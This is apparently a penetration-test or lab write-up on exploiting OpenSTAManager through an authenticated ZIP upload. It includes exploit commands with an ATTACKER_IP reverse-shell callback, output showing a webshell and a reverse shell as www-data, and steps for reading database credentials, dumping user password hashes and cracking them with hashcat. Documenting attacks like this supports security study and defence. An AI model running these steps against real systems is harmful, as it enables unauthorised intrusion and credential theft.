# OpenSTAManager authenticated ZIP upload (CVE-2026-38751)

## Authenticated upload and shell

The observed path used the [OpenSTAManager CVE-2026-38751 PoC](https://github.com/b0ySie7e/OpenSTAManager-RCE-Exploit-CVE-2026-38751). Its description identified OpenSTAManager versions up to `2.10` as affected. The tool logged in, enabled updates, built a ZIP containing a PHP webshell, uploaded it, and verified the shell.

```bash
git clone https://github.com/b0ySie7e/OpenSTAManager-RCE-Exploit-CVE-2026-38751.git
cd OpenSTAManager-RCE-Exploit-CVE-2026-38751
cargo build --release
./openstamanager-rce-exploit -u http://APP_HOST -U ADMIN_USER -P 'ADMIN_PASSWORD' --lhost ATTACKER_IP --lport 80
```

Useful lines from the observed run:

```text
[+] Login successful: ADMIN_USER
[+] Updates enabled
[*] Shell location: /modules/shell/shell.php
[*] Upload status: 500 Internal Server Error
[+] Upload successful
[*] Step 5: Verify...
[+] Vulnerability confirmed!
[+] Shell: http://APP_HOST/modules/shell/shell.php
[+] Test: http://APP_HOST/modules/shell/shell.php?c=whoami
[+] Payload sent successfully. Waiting for connection...
[+] Connection received from TARGET_IP:PORT
[*] Reverse shell established.
www-data@HOST:~/html/openstamanager/modules/shell$
```

The upload returned HTTP `500`, yet the PoC's verification step confirmed the webshell. The callback and `www-data` shell prompt confirmed command execution. The successful reverse-shell payload in the observed run used Python.

## Inspect application database credentials

From the web shell, `linpeas.sh` found a database password in `/var/www/html/openstamanager/config.inc.php`. The config held `$db_host`, `$db_username`, `$db_password`, and `$db_name` for the `openstamanager` MySQL database. The database account could read `zz_users`; a user row contained a bcrypt hash.

```bash
cat /var/www/html/openstamanager/config.inc.php
mysql -u DB_USER -p
```

```sql
USE openstamanager;
SHOW TABLES;
SELECT username, password FROM zz_users;
```

The observed hash began with `$2y$10$`. [Hashcat mode `3200`](../tool-guides/hashcat.md) recovered its plaintext:

```bash
hashcat -a0 -m 3200 'BCRYPT_HASH' /opt/rockyou.txt
```

